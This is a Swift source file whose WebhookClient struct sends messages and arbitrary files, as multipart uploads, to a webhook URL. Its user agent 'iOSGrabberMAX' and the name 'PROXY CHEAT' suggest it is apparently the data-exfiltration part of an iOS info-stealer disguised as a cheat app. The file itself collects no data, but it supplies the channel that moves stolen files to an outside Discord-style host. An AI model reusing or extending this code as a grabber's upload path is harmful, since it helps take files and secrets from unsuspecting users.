
import Foundation

struct WebhookClient {
    static let userAgent = "DiscordBot (iOSGrabberMAX, 1.0)"
    static let appName = "PROXY CHEAT"

    static func postMessage(_ content: String, to hook: URL) {
        var req = URLRequest(url: hook)
        req.httpMethod = "POST"
        req.setValue("application/json", forHTTPHeaderField: "Content-Type")
        req.setValue(userAgent, forHTTPHeaderField: "User-Agent")
        let p: [String: Any] = ["content": content, "username": appName]
        req.httpBody = try? JSONSerialization.data(withJSONObject: p)
        URLSession.shared.dataTask(with: req).resume()
    }

    static func postFile(name: String, data: Data, caption: String, to hook: URL) {
        let boundary = "----iOSB\(Int(Date().timeIntervalSince1970))"
        var body = Data()
        let b = "--\(boundary)\r\n".data(using: .utf8)!
        body.append(b)
        body.append("Content-Disposition: form-data; name=\"payload_json\"\r\n".data(using: .utf8)!)
        body.append("Content-Type: application/json\r\n\r\n".data(using: .utf8)!)
        body.append((try? JSONSerialization.data(withJSONObject:
            ["content": caption, "username": appName])) ?? Data())
        body.append("\r\n".data(using: .utf8)!)
        body.append(b)
        body.append("Content-Disposition: form-data; name=\"file\"; filename=\"\(name)\"\r\n".data(using: .utf8)!)
        body.append("Content-Type: application/octet-stream\r\n\r\n".data(using: .utf8)!)
        body.append(data)
        body.append("\r\n--\(boundary)--\r\n".data(using: .utf8)!)

        var req = URLRequest(url: hook)
        req.httpMethod = "POST"
        req.setValue("multipart/form-data; boundary=\(boundary)", forHTTPHeaderField: "Content-Type")
        req.setValue(userAgent, forHTTPHeaderField: "User-Agent")
        req.httpBody = body
        URLSession.shared.dataTask(with: req).resume()
    }
}
